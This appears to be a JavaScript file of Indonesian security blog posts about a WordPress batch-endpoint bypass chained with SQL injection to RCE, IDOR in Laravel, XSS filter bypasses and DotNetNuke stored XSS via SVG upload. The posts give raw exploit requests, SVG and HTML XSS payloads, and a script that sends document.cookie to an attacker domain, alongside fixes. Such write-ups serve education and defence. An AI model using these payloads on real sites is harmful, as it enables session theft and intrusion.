// =============================================
// BLOG ARTICLE CONTENT (loaded on blog-post pages only)
// =============================================

const BLOG_CONTENT = {
    1: `<h2>WP2Shell (Weekend to Shell Edition)</h2>
<p>Halo, selamat datang kembali, udah lama nggak nulis! Saya pengen banget ngasih alasan yang keren kenapa akhir-akhir ini jarang nulis selain sekadar "lagi sibuk". Tapi ya karena kerjaan dan PoC (yang belum di-publish) nggak bisa bohong: saya emang beneran sibuk.</p>
<p>Seperti yang mungkin udah diketahui sama seisi internet, tapi saya ulangin lagi buat yang mungkin lagi bertapa di goa: WordPress versi core 6.8.0 sampai 6.8.5, 6.9.0 sampai 6.9.4, dan 7.0.0 sampai 7.0.1 itu vulnerable (rentan) terhadap pre-authentication SQL injection lewat endpoint batch REST API. Ada celah "route confusion" (CVE-2026-63030) yang bikin nested batch requests bisa nge-bypass pengecekan autentikasi. Digabungin sama celah SQL injection (CVE-2026-60137) di parameter <code>author_exclude</code> dari <code>/wp/v2/categories</code>, penyerang yang nggak punya akses (unauthenticated) bisa narik seluruh isi database, termasuk kredensial user.</p>
<p>Bahkan, buat versi 6.9.0 - 6.9.4 dan 7.0.0 - 7.0.1, celah ini bisa dieksploitasi sampai dapet Full Remote Code Execution (RCE) tanpa butuh autentikasi sama sekali.</p>
<p>Sekarang, mari saya ceritain gimana cerita <em>weekend</em> saya lenyap gara-gara bug ini.</p>
<p><img src="assets/blog/wp2shell/1.-weekend.jpg" alt="Weekend to Shell" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>What-Press?</h2>
<p>Kalo jaman sekarang masih ada yang nanya WordPress itu apa... menurut Wikipedia:</p>
<blockquote><p>WordPress (WP, atau WordPress.org) adalah sistem manajemen konten web. Awalnya dibuat sebagai alat untuk menerbitkan blog tapi udah berevolusi untuk mendukung publikasi konten web lainnya, termasuk website tradisional, mailing list, forum, galeri media, situs membership, LMS, dan toko online. Tersedia gratis dan open-source, WordPress adalah CMS paling populer – dipakai oleh 22.52% dari top 1 juta website pada Desember 2024.</p></blockquote>
<p>Nah karena ini udah tahun 2026, mari kita cek lagi statistiknya:</p>
<p><img src="assets/blog/wp2shell/2.-build-with-1.png" alt="Stats" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p><img src="assets/blog/wp2shell/3.-build-with-2.png" alt="Stats 2" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Keren, jadi sekarang WordPress merepresentasikan 40% dari seluruh CMS di internet. Saya harap nggak ada yang nemu pre-authenticated RCE di dalamnya...</p>
<p><img src="assets/blog/wp2shell/4.-uh-oh.jpg" alt="Uh oh" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>CVE-2026-63030 - Batch endpoint route confusion</h2>
<p>Sesuai namanya, celah ini sembunyi di fitur <em>batch request</em> milik WordPress. Normalnya, ini dipakai buat nerima satu request dari user tepercaya dan mengeksekusi N request atau sub-request ke internal yang mendukung Batching (contoh: users, posts, tags, categories, dll).</p>
<p>Masalahnya muncul ketika attacker ngasih format URL yang nggak valid, yang bikin kegagalan WordPress sedemikian rupa, array internal yang nanganin batch request jadi misaligned (kacau posisinya). Kekacauan ini bikin salah asosiasi antara "ke mana request dikirim" dan "permission apa yang dibutuhin buat request itu".</p>

<h2>Handling unhandled edgecases</h2>
<p><img src="assets/blog/wp2shell/5.-edgecase.webp" alt="Edgecase" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Misalnya, ini contoh request HTTP legitimate sederhana yang manggil batch endpoint:</p>
<pre><code>POST /?rest_route=/batch/v1 HTTP/1.1
Host: wp2shell
Content-Length: 134
Content-Type: application/json

{
  "requests": [
    {
      "method": "POST",
      "path": "/wp/v2/users",
      "body": {
        "username": "ptt",
        "email": "ptt@test.test",
        "password": "test"
      }
    }
  ]
}</code></pre>
<p>Karena kita nggak ngasih info user yang valid, secara default semua batch bakal dieksekusi sebagai user 0 Anonymous (Inget-inget soal Anonymous ini ya, bakal kepake nanti) dan tentu aja, kita dapet respons 401 yang ngasih tau kalo kita nggak boleh bikin user baru.</p>

<pre><code>HTTP/1.1 207 Multi-Status
Date: Mon, 20 Jul 2026 15:53:20 GMT

{
  "responses": [
    {
      "body": {
        "code": "rest_cannot_create_user",
        "message": "Sorry, you are not allowed to create new users.",
        "data": { "status": 401 }
      },
      "status": 401
    }
  ]
}</code></pre>

<p>Nah, di sinilah kita masuk ke jalan yang salah dan masuk ke ExploitLand™.</p>
<pre><code>POST /?rest_route=/batch/v1 HTTP/1.1
Host: wp2shell
Content-Length: 207
Content-Type: application/json

{
  "requests": [
    {
      "method": "POST",
      "path": "//"
    },
    {
      "method": "POST",
      "path": "/wp/v2/users",
      "body": {
        "username": "ptt",
        "email": "ptt@test.test",
        "password": "test"
      }
    },
    {
      "method": "POST",
      "path": "/batch/v1"
    }
  ]
}</code></pre>

<p>Responsnya:</p>
<pre><code>{
  "responses": [
    {
      "body": {
        "code": "parse_path_failed",
        "message": "Could not parse the path."
      },
      "status": 400
    },
    {
      "body": { "responses": [] },
      "status": 207
    },
    {
      "body": {
        "code": "rest_batch_not_allowed",
        "message": "The requested route does not support batch requests."
      },
      "status": 400
    }
  ]
}</code></pre>

<p>Oke, kita ngirim 3 request batch dan dapet 3 respons:</p>
<ol>
<li>Elemen path kayak "//" itu invalid, makanya ngereturn "parse_path_failed" dengan status 400. Sesuai ekspektasi.</li>
<li>POST ke "/wp/v2/users" ngereturn <strong>207</strong> alih-alih 401 Unauthorized. <strong>EXCEPTION!</strong></li>
<li>POST final ke "/batch/v1" ngereturn error karena nggak support batch. Sesuai ekspektasi.</li>
</ol>
<p>TUNGGU, APA??? 207 alih-alih 401???</p>
<p>Sayangnya, karena batch ini tetep jalan sebagai Anonymous, kita tetep nggak bisa bikin user secara langsung meskipun 401-nya udah di-bypass.</p>

<h2>Why does this happen? (Too long, will read)</h2>
<p>Singkatnya: Karena <em>failure case</em> cuma di-push ke array <code>$requests</code> tapi nggak ke array <code>$matches</code>. Akhirnya, request ke endpoint valid ("/wp/v2/users") malah dieksekusi pakai hak akses (permissions) dari request <em>selanjutnya</em> di dalam array tersebut (yaitu "/batch/v1" yang kebetulan emang bisa diakses sama anonymous).</p>

<h2>Batching batches</h2>
<p><img src="assets/blog/wp2shell/6.-yo-requests.jpg" alt="Yo requests" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Request batch bisa ngandung sub-request yang punya sub-sub-request, dan seterusnya. Hal yang menarik adalah <em>method enforcement</em> dari top-level nggak turun ke bawah. Biasanya batch cuma ngebolehin POST, PUT, PATCH, DELETE, tapi sub-request malah bisa dapet akses GET. Jadi kita bisa nyoba list semua users atau posts.</p>
<p><img src="assets/blog/wp2shell/7.-almost.jpg" alt="Almost" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>CVE-2026-60137 - SQL Injection</h2>
<p>Kalo bagian di atas bikin pusing, tenang, ini bagian gampangnya. Ada celah SQL injection klasik di parameter <code>author__not_in</code> yang sebenernya gampang banget ditemuin.</p>
<p><img src="assets/blog/wp2shell/8.-sqli.jpg" alt="SQLi" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Masalahnya adalah, celah ini "practically unreachable" secara normal karena ada sanitasi string. Tapi dengan nge-chain sama <em>auth bypass</em> sebelumnya, kita bisa manggil SQLi ini lewat batch request (GET <code>/wp/v2/posts/9999?author_exclude=0...</code>)!</p>

<h2>Pre-Authenticated SQLi by chaining CVE-2026-63030 &amp; CVE-2026-60137</h2>
<p><img src="assets/blog/wp2shell/9.-strong.jpg" alt="Strong" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Yup, tebakan kalian bener! Kalo kita nggak bisa manggil SQLi secara langsung, kita panggil secara nggak langsung lewat batch requests. Gabungin teori di atas, kita bisa bikin request maut yang pada akhirnya nge-return data dari database tanpa butuh login.</p>

<h2>Black Magiks - SQLi to RCE</h2>
<p>Biasanya, nemu SQLi tanpa login itu udah kelar dan kita bisa tidur nyenyak. SQLi diubah jadi RCE biasanya butuh nge-crack hash admin. Tapi... gimana kalo ada cara <em>black magicks</em> di komponen batch yang bikin RCE langsung dapet?</p>
<p><img src="assets/blog/wp2shell/10.-not-expecting-that.jpeg" alt="Not expecting that" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Inget soal Anonymous di awal? Gimana kalo kita nggunain <em>privilege chain</em> yang lupa nge-downgrade akses, buat nge-set diri kita sendiri jadi Admin? Kalo berhasil, hidup bakal gampang banget: kita tinggal bikin user admin baru via batch POST.</p>

<h2>Fake posts, real cache, &amp; 7th union</h2>
<p>Lem yang bikin ini semua mungkin adalah oEmbed-cache. Dengan masukin <code>[embed]</code> ke dalam konten post ephemeral buatan kita, kita bisa nge-trigger fungsi oEmbed. Untuk lakuin ini, kita butuh eksekusi 7 query UNION beruntun yang bikin "family tree" post di WordPress menangis histeris.</p>
<p>Kita bakal nyisipin objek fake cache, nav_menu_item, hingga ngebajak <em>current user</em> buat nge-set session jadi user ID 1 (Admin) di background. Akhirnya, WordPress bakal ngejalanin request "create user" pakai hak akses Admin tadi, dan BOOM, user admin abal-abal berhasil dibuat!</p>

<p><img src="assets/blog/wp2shell/11.-long-post.jpg" alt="Long post" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Dan kemenangan berpihak pada kita!</p>
<p><img src="assets/blog/wp2shell/12.-admin-created.png" alt="Admin created" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>Admin 2 RCE</h2>
<p>Sekarang kita punya akun admin, dapetin RCE mah ibarat jalan-jalan sore. Salah satu cara terfavorit adalah edit langsung file PHP bawaan dari theme atau plugin (halo lagi, plugin Dolly!).</p>
<p>Kita masukin PHP code jahat kita ke <code>hello.php</code>:</p>
<p><img src="assets/blog/wp2shell/13.-write-php.png" alt="Write PHP" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Lalu, aktifin pluginnya:</p>
<p><img src="assets/blog/wp2shell/14.-activate-plugin.png" alt="Activate Plugin" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Dan terakhir, selamat datang di shell:</p>
<p><img src="assets/blog/wp2shell/15.-rce.png" alt="RCE" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>Kesimpulan</h2>
<p>Gila ya, recap <em>weekend</em> ini: Sebuah bug "route-confusion" yang awalnya cuma keliatan kayak <em>auth bypass</em> 401 sepele, di-chain sama SQL injection yang WordPress udah pagerin ketat pake sanitasi. Secara individu, mereka cuma Medium dan High. Tapi pas digabungin? Attacker tanpa akun bisa merampok seluruh isi database kalian.</p>
<p>Dan karena dua CVE rupanya belum cukup buat satu artikel, kita terus ngulik. Ternyata batch machinery yang nge-bypass auth itu juga lupa nge-downgrade privilege pas nge-set <em>current user</em>. Lewat 7 UNION, fake oEmbed cache, dan customizer changeset, sang user Anonymous tiba-tiba duduk di kursi Admin. Pre-auth SQLi berujung RCE full, tanpa perlu nge-crack hash sama sekali.</p>
<p>Tapi harus saya akuin, mayoritas instalasi WordPress publik langsung nge-patch hampir seketika. Saya nyaksiin sendiri environment lab saya langsung ter-patch otomatis dalam dua jam setelah di-deploy.</p>
<p><img src="assets/blog/wp2shell/16.-conclusions-1.png" alt="Conclusions 1" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Jujur soal eksploit pertama yang turun hari Sabtu: itu bukan cerita lengkapnya. Awalnya cuma jalan pake UNION, dan RCE-nya ngandelin OUTFILE yang butuh miskonfigurasi yang jarang ditemuin. Tapi dunia ini gerak cepet. Hari Minggunya ada jalan tembus bikin admin dan webshell tanpa butuh OUTFILE. Lalu ada lagi varian time-based blind SQLi buat kondisi di mana UNION nggak bisa dipake.</p>
<p><img src="assets/blog/wp2shell/17.-read-the-room.gif" alt="Read the room" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>WAF vendor juga nggak tidur kok. Filter buat PoC ini langsung nongol, barengan sama template deteksi Nuclei.</p>
<p><img src="assets/blog/wp2shell/18.-conclusions-2.png" alt="Conclusions 2" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Kalo kalian masih running WordPress 6.8.0-6.8.5, 6.9.0-6.9.4, atau 7.0.0-7.0.1, mending <strong>PATCH SEKARANG JUGA</strong>, jangan nunggu selesai baca ini.</p>
<p>Kalo nggak bisa nge-patch langsung, matiin aja atau rate-limit batch endpoint-nya. Nggak bakal nyembuhin SQLi-nya, tapi nutup pintu yang kita pake buat nembus ke sana.</p>
<p>Selesai sudah weekend ini. Saya mau lanjut tidur.</p>
<p><img src="assets/blog/wp2shell/19.-conclusions-3.png" alt="Conclusions 3" style="width:100%;border-radius:8px;margin:16px 0;"></p>
`,

    2: `<h2>IDOR: Ganti Satu Angka, Akses Data Orang Lain</h2>
<p>Dalam daftar OWASP Top 10, Insecure Direct Object Reference (IDOR) sering kali dikategorikan di bawah Broken Access Control. IDOR adalah salah satu kerentanan logika bisnis yang paling sering ditemui dalam pengujian API. Alasan utamanya adalah kesederhanaan eksploitasi di satu sisi, namun sangat sulit dideteksi oleh vulnerability scanner otomatis di sisi lain. Scanner otomatis hanya melihat bahwa server mengembalikan kode status <code>200 OK</code> dengan format JSON yang valid, tanpa mengetahui apakah data tersebut boleh diakses oleh user yang sedang login.</p>

<h2>Skenario Pengujian Multi-Akun</h2>
<p>Untuk menguji IDOR secara valid, kita memerlukan minimal dua akun dengan tingkat hak akses yang sama (sebut saja Akun A dan Akun B). Tujuannya adalah membuktikan adanya kebocoran data antar pengguna dengan level horizontal.</p>

<p>Misalkan kita memiliki API endpoint untuk mengunduh laporan keuangan berformat PDF:</p>
<pre><code>GET /api/v1/invoices/958102/download
Authorization: Bearer [Token_Akun_A]</code></pre>

<p>Di background, Burp Suite kita akan merekam request tersebut. Kemudian, kita melakukan login dengan Akun B untuk mendapatkan <code>[Token_Akun_B]</code>. Di dalam Burp Suite Repeater, kita ubah token autentikasi menjadi milik Akun B, namun tetap meminta ID invoice milik Akun A:</p>

<pre><code>GET /api/v1/invoices/958102/download
Authorization: Bearer [Token_Akun_B]</code></pre>

<p>Jika server mengembalikan file PDF milik Akun A, maka celah IDOR terkonfirmasi.</p>

<h2>Mengapa Ini Bisa Terjadi di Sisi Backend?</h2>
<p>Di sisi kode backend (misalnya menggunakan PHP/Laravel), bug ini biasanya terjadi karena developer melakukan query database secara langsung tanpa memvalidasi kepemilikan resource. Contoh kode backend yang rentan:</p>

<pre><code>// Controller yang rentan IDOR
public function downloadInvoice($id) {
    // Mengambil invoice langsung berdasarkan ID tanpa mengecek relasi user
    $invoice = Invoice::find($id); 
    
    if (!$invoice) {
        return response()->json(['message' => 'Not Found'], 404);
    }
    
    return response()->download($invoice->file_path);
}</code></pre>

<p>Kode di atas berasumsi bahwa karena user sudah memiliki token JWT yang valid (karena melewati auth middleware), maka request tersebut aman. Padahal, auth middleware hanya memverifikasi *siapa* pengirimnya, bukan *apa* yang boleh diaksesnya.</p>

<h2>Cara Memperbaiki di Laravel</h2>
<p>Untuk memperbaikinya di Laravel, query harus dibatasi (scoped) ke user yang sedang terautentikasi, atau menggunakan Laravel Policies:</p>

<pre><code>// Solusi 1: Scoped Query (Simple & Efektif)
public function downloadInvoice($id) {
    $invoice = auth()->user()->invoices()->find($id);
    
    if (!$invoice) {
        return response()->json(['message' => 'Unauthorized or Not Found'], 403);
    }
    
    return response()->download($invoice->file_path);
}

// Solusi 2: Laravel Policy (Lebih Scalable)
public function downloadInvoice(Invoice $invoice) {
    $this->authorize('view', $invoice); // Memicu InvoicePolicy
    return response()->download($invoice->file_path);
}</code></pre>

<p>Dengan menerapkan validasi di tingkat query atau authorization policy, sistem secara otomatis akan memblokir upaya manipulasi parameter ID oleh pengguna yang tidak berhak.</p>`,

    3: `<h2>XSS Lebih dari Sekadar Alert Box: Dari Popup ke Session Hijacking</h2>
<p>Banyak developer pemula menganggap remeh Cross-Site Scripting (XSS). Ketika dilaporkan adanya celah XSS, tanggapan yang sering muncul adalah: <i>"Ah, itu kan cuma bisa memunculkan popup box di browser sendiri, dampaknya apa?"</i>. Ini adalah kesalahpahaman yang berbahaya. Alert box hanyalah cara pentester membuktikan bahwa script JavaScript arbitrary dapat dieksekusi di browser korban. Dampak sesungguhnya dari XSS jauh lebih merusak dari sekadar popup.</p>

<h2>Bypass Filter Regex Sederhana</h2>
<p>Saat melakukan audit pada sebuah form komentar, saya menemukan bahwa sistem mencoba melakukan sanitasi input dengan menghapus tag <code>&lt;script&gt;</code> menggunakan fungsi regex replace yang naif:</p>

<pre><code>// Kode sanitasi rentan di backend
$comment = preg_replace('/&lt;script&gt;/i', '', $input);</code></pre>

<p>Filter semacam ini sangat mudah ditembus karena hanya mencari kecocokan string yang eksak secara case-insensitive. Beberapa cara untuk mem-bypass filter ini:</p>
<ul>
    <li><strong>Nesting Tags:</strong> Mengirimkan payload <code>&lt;scr&lt;script&gt;ipt&gt;</code>. Ketika bagian dalam dihapus oleh regex, sisa karakter di kiri dan kanan akan menyatu kembali membentuk tag <code>&lt;script&gt;</code> baru.</li>
    <li><strong>Event Handlers:</strong> Menggunakan elemen HTML lain seperti gambar atau SVG yang memicu JavaScript melalui event handler:
        <pre><code>&lt;img src="x" onerror="alert(1)"&gt;</code></pre>
    </li>
    <li><strong>Javascript URI Scheme:</strong> Memanfaatkan tag tautan:
        <pre><code>&lt;a href="javascript:alert(1)"&gt;Klik di sini&lt;/a&gt;</code></pre>
    </li>
</ul>

<h2>Skenario Serangan Nyata: Session Hijacking</h2>
<p>Apabila penyerang berhasil menempatkan script XSS permanen (Stored XSS) di halaman yang sering diakses user (seperti halaman detail profil atau feed berita), penyerang dapat menyuntikkan script senyap untuk mencuri cookie sesi aktif:</p>

<pre><code>&lt;script&gt;
// Script senyap untuk mengirim cookie ke server penyerang
new Image().src = 'https://attacker-domain.com/log?cookie=' + encodeURIComponent(document.cookie);
&lt;/script&gt;</code></pre>

<p>Ketika korban membuka halaman tersebut, browser mereka secara otomatis akan memuat gambar palsu tersebut dan mengirimkan isi <code>document.cookie</code> ke server penyerang. Jika session token tidak dilindungi dengan flag keamanan yang tepat, penyerang dapat langsung menyalin token tersebut ke browser mereka dan masuk ke akun korban tanpa perlu mengetahui username atau password.</p>

<h2>Langkah Pengamanan</h2>
<p>Ada beberapa layer pertahanan untuk mematikan ancaman XSS secara total:</p>
<ol>
    <li><strong>HttpOnly Cookies:</strong> Setel cookie sesi Anda dengan flag <code>HttpOnly</code>. Flag ini mencegah JavaScript (dan dengan demikian script XSS) untuk membaca isi cookie via <code>document.cookie</code>.</li>
    <li><strong>Context-Aware Output Encoding:</strong> Gunakan templating engine yang aman (seperti Blade di Laravel dengan syntax <code>{{ $data }}</code> atau Twig) yang secara otomatis melakukan HTML encoding pada variabel sebelum ditampilkan ke browser.</li>
    <li><strong>Content Security Policy (CSP):</strong> Terapkan header CSP pada web server Anda untuk membatasi asal script yang boleh dijalankan oleh browser:
        <pre><code>Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted-cdn.com;</code></pre>
    </li>
</ol>`,

    4: `<h2>DotNetNuke: XSS to RCE (CVE-2026-40321)</h2>
<p><img src="assets/blog/dnn/pentest-tools.com-blog-dotnetnuke-xss-to-rce.png" alt="DotNetNuke XSS to RCE" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Pernah nggak sih ngerasain hari di mana kalian mikir dapet 0-day, tapi ternyata cuma gara-gara ngetes di versi lama alias itu kerentanan yang udah ketahuan, jadi kalian mutusin buat nginstall versi terbaru buat mastiin kalian yang salah, dan akhirnya malah dapet beneran 0-day beneran?</p>
<p>Yah, saya ngerasain hari kayak gitu akhir-akhir ini (makasih udah nanya) dan, layaknya orang waras di zaman sekarang, saya nulis blog tentang itu.</p>
<p><img src="assets/blog/dnn/ghost-in-the-xss.png" alt="Ghost in the XSS" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p><strong>Disclaimer:</strong> Saya nggak bisa sepenuhnya mengklaim ide RCE ini (vektornya iya, idenya nggak) karena ini asalnya dari kata-kata sakti Adrian Furtuna: "Oke, tapi impact-nya apa? Bisa dapet RCE nggak?" yang lalu saya jawab dengan sangat cerdas, tenang, dan *insert kata sifat positif lain*: "Uhhh … ummm … gatau deh ¯\\_(ツ)_/¯? Kasi saya waktu 5 menit buat nyari tahu."</p>

<h2>So what is a DNN?</h2>
<p>Kalo kalian nanya Gemini tanpa konteks, dia bakal jawab soal <em>Deep Neural Networks</em>.<br>Kalo kalian nanya Yahoo Finance, itu nama pendek buat saham Denison Mines Corp.<br>Kalo kalian nanya Wikipedia, mungkin bakal dikasih tau soal <em>Dinosaur News Network</em>.</p>
<p>Intinya, buat keperluan hari ini, DNN adalah software open source, ditulis dalam .NET, yang kita tes (sedikit gak sengaja), dan di mana kita nemuin 0-day (sedikit sengaja).</p>
<p>Menurut kata-kata dari DNN sendiri, mereka adalah:</p>
<blockquote><p>DNN® (sebelumnya DotNetNuke®) adalah platform manajemen konten web open-source (CMS) terkemuka di ekosistem Microsoft. … DNN Platform telah diunduh lebih dari 8 juta kali dan menjalankan lebih dari 750.000 website secara global. Komunitas yang berisi lebih dari 1 juta anggota membentuk jaringan dukungan yang kuat.</p></blockquote>
<p>Ini juga dianggap sebagai "#1 Open-Source CMS, Berbasis Teknologi Microsoft".</p>
<p>Kalo kita nanya temen lama kita Shodan buat nyari situs yang nge-set cookie <code>dnn_IsMobile</code>, kita bakal dapet sekitar 1645 server yang terekspos online (April 17, 2026):</p>
<p><img src="assets/blog/dnn/shodan-map.png" alt="Shodan Map" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Buat yang penasaran, puncak tertinggi DNN yang terekspos online ada di bulan Oktober 2017 dan 2018 (~6 ribu server). Tebakan saya sih ini karena masuknya banyak honeypot yang nyoba deteksi eksploitasi celah kayak CVE-2017-9822, CVE-2018-15811, CVE-2018-15812, CVE-2018-18325 atau CVE-2018-18326.</p>
<p><img src="assets/blog/dnn/shodan-trends.png" alt="Shodan Trends" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Sebagai alternatif, kalo kalian butuh opini kedua atau punya PTSD sama AI pembunuh yang nyetrum sistem kalian, kalian bisa nanya Censys (query: <code>(host.services.software.vendor = "dnnsoftware" or web.software.vendor = "dnnsoftware")</code>). Kesimpulannya, Censys bilang ada sekitar 1.3 ribu host:</p>
<p><img src="assets/blog/dnn/censys.png" alt="Censys" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p><strong>TL;DR:</strong> Kebenaran mungkin ada di tengah-tengah.</p>

<h2>Old XSS exploits</h2>
<p>Kita nemuin 3 XSS berikut ini di dua versi lama DNN yang berbeda. Saya nggak pernah tau persis versi berapa, jadi saya nggak bisa ngasih tau pasti versi DNN mana yang rentan sama payload XSS mana.</p>
<p><img src="assets/blog/dnn/i-am-confused.png" alt="Confused" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>Bypassing filters via newlines, concatenations, and hex encoding</h2>
<p>XSS pertama ngegunain 2 teknik bypass:</p>
<ol>
<li>Buat masukin elemen "onload", filter DNN nyari pola " on" dan "/on" (spasi atau garis miring diikuti string "on") yang bisa saya lewatin dengan masukin karakter spasi putih kayak TAB atau New Line sebelum atribut "onload".</li>
<li>Karena DNN memblacklist beberapa kata dan karakter (kayak "javascript", "(", ")", dll.), kita pake hex encoding JavaScript buat nyelundupin kurung ngelewatin filter. Kita juga pake protokol "document.location" + "javascript" yang kita pisah dan gabung lagi pake string concatenation, supaya berfungsi kayak "eval" dadakan yang ngonversi karakter hex encoding jadi payload JS yang valid.</li>
</ol>
<pre><code>&lt;svg xmlns="http://www.w3.org/2000/svg"	onload="document.location='javas'+'cript:alert\\x28document.location\\x29'"&gt;
&lt;/svg&gt;</code></pre>

<h2>Using XMLNS to hide the script tag</h2>
<p>Apa sih SVG itu selain seonggok XML yang dibikin lebih sok elegan?</p>
<p>Karena server nyajiin dan browser nge-parse file SVG sebagai elemen bertipe "image/svg+xml", kita bisa manfaatin atribut spesifik XML, dalam hal ini XML Namespaces (XMLNS), buat nge-bypass filter yang nyari "&lt;script".</p>
<pre><code>&lt;x:svg xmlns:x="http://www.w3.org/2000/svg"&gt;
&lt;x:script&gt;
document.location='javas'+'cript:alert\\x28document.domain\\x29'
&lt;/x:script&gt;
&lt;/x:svg&gt;</code></pre>

<h2>When in doubt … swig port</h2>
<p>Seperti biasa, Portswigger dateng menyelamatkan dengan payload XSS non-standar yang langsung jalan:</p>
<pre><code>&lt;svg width="200" height="200" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"&gt;
&lt;animate xlink:href="#xss" attributeName="href" dur="5s" repeatCount="indefinite" keytimes="0;0;1" values="https://portswigger.net?;javascript:alert(1);0" /&gt;
&lt;a id="xss"&gt;&lt;text x="20" y="20"&gt;XSS&lt;/text&gt;&lt;/a&gt;
&lt;/svg&gt;</code></pre>
<p><em>Note: Beda dari payload sebelumnya yang langsung trigger otomatis pas diakses, user harus ngeklik elemen teks 'XSS' buat nge-trigger ini.</em></p>

<h2>PTT-2026-001 / CVE-2026-40321 – stored Cross-Site Scripting via SVG</h2>
<h2>Alert something 0-day-ed</h2>
<p><img src="assets/blog/dnn/something-happened.png" alt="Something Happened" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Sekarang setelah kita ngebahas masa lalu, waktunya buat sesi "buang yang lama, masukin yang nggak-baru-baru-amat". Kalo kalian ngarepin elemen SVG bersarang yang kompleks buat ngebingungin filter XSS DNN, yah, maaf ya, itu nggak bakal kejadian di sini. Kalian cuma butuh tag <code>a</code> dengan atribut <code>href</code> yang ngandung URL pake protokol "javascript" (browser modern emang terbaik!).</p>
<p>Inilah biang kerok yang ngehasilin XSS pas diklik korban:</p>
<pre><code>&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;
&lt;a href="javascript:alert(1)"&gt;
&lt;text x="40" y="350" font-size="10em" class="heavy"&gt;
Click me!
&lt;/text&gt;
&lt;/a&gt;
&lt;/svg&gt;</code></pre>
<p>Tentu aja kita perlu cara buat ngupload SVG jahat ini ke server. Biar berhasil, kita bakal daftar akun user baru dan nggunain HTTP request berikut buat ngupload filenya ke DNN:</p>
<pre><code>POST /API/InternalServices/FileUpload/UploadFromLocal HTTP/1.1
Host: latest.dnndev.me
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:147.0) Gecko/20100101 Firefox/147.0
ModuleId: 
TabId: 26
RequestVerificationToken: N3aoXvKgez-NfYD7YPWMHVHYsUqfx-EKn_WrrDSlW79jcIyjzajQ4UuUxeB3KreyQKgGNSg1iQ3Hiue10
X-Requested-With: XMLHttpRequest
Content-Type: multipart/form-data; boundary=----geckoformboundary6546ec685577efa6bad3615974653b78
Content-Length: 1041
Origin: http://latest.dnndev.me
Cookie: ***TRUNCATED***

------geckoformboundary6546ec685577efa6bad3615974653b78
Content-Disposition: form-data; name="folder"

Users/001/01/1/
------geckoformboundary6546ec685577efa6bad3615974653b78
Content-Disposition: form-data; name="filter"

bmp,gif,ico,jpeg,jpg,jpe,png,svg
------geckoformboundary6546ec685577efa6bad3615974653b78
Content-Disposition: form-data; name="extract"

false
------geckoformboundary6546ec685577efa6bad3615974653b78
Content-Disposition: form-data; name="overwrite"

false
------geckoformboundary6546ec685577efa6bad3615974653b78
Content-Disposition: form-data; name="validationCode"

STHxI+SgfmsxM06evTh4/f8yr9cwaUpndz33lPupqqd3Wm94gEAO9c3YUX8Z1MSL
------geckoformboundary6546ec685577efa6bad3615974653b78
Content-Disposition: form-data; name="postfile"; filename="xss1.svg"
Content-Type: image/svg+xml

&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;&lt;a href="javascript:alert(1)"&gt;&lt;text x="40" y="350" font-size="10em" class="heavy"&gt;Click me!&lt;/text&gt;&lt;/a&gt;&lt;/svg&gt;

------geckoformboundary6546ec685577efa6bad3615974653b78--</code></pre>
<p>Responsnya:</p>
<pre><code>HTTP/1.1 200 OK
Cache-Control: no-cache
Pragma: no-cache
Content-Type: text/plain; charset=utf-8
Expires: -1
Set-Cookie: dnn_IsMobile=False; path=/; HttpOnly
Set-Cookie: dnn_IsMobile=False; path=/; HttpOnly
Set-Cookie: language=en-US; path=/; HttpOnly
X-XSS-Protection: 1; mode=block
X-Frame-Options: SAMEORIGIN
Date: Wed, 21 Jan 2026 16:35:50 GMT
Content-Length: 243

{"path":"/Portals/_default/Users/001/01/1/xss1.svg?ver=TdajN0ZdWdC8SxgUYApVRQ%3d%3d","orientation":1,"alreadyExists":false,"message":null,"fileIconUrl":"/icons/sigma/ExtFile_32x32_Standard.png","fileId":101,"fileName":"xss1.svg","prompt":null}</code></pre>
<p>Upload - tampilan browser:</p>
<p><img src="assets/blog/dnn/upload---browser-view.png" alt="Upload Browser View" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p><em>Note 1: Ada berbagai endpoint yang bisa kalian pake buat ngupload filenya.<br>Note 2: Kalo filenya nggak lolos filter, DNN nggak bakal ngupload filenya ke server kayak yang kalian liat di "xss2.svg".<br>Note 3: Beda user beda ID. Di kasus ini, akun SuperUser punya ID 1 dan bakal ngupload file ke "Users/001/01/1/". User 2 cuma bisa ngupload ke "Users/002/02/2/", dan seterusnya.</em></p>
<p>Nah, kayak yang kalian liat dari respons HTTP, kita bisa nemuin file yang diupload di URL ini: <code>http://latest.dnndev.me/Portals/_default/Users/001/01/1/xss1.svg</code></p>
<p>Begitu terupload, file ini dianggep sebagai resource "publik" dan kalian bisa ngasih liat itu ke user login atau nggak yang ngakses link-nya.</p>
<p>Nge-trigger XSS saat di-klik - tampilan browser:</p>
<p><img src="assets/blog/dnn/trigger-xss.png" alt="Trigger XSS" style="width:100%;border-radius:8px;margin:16px 0;"></p>
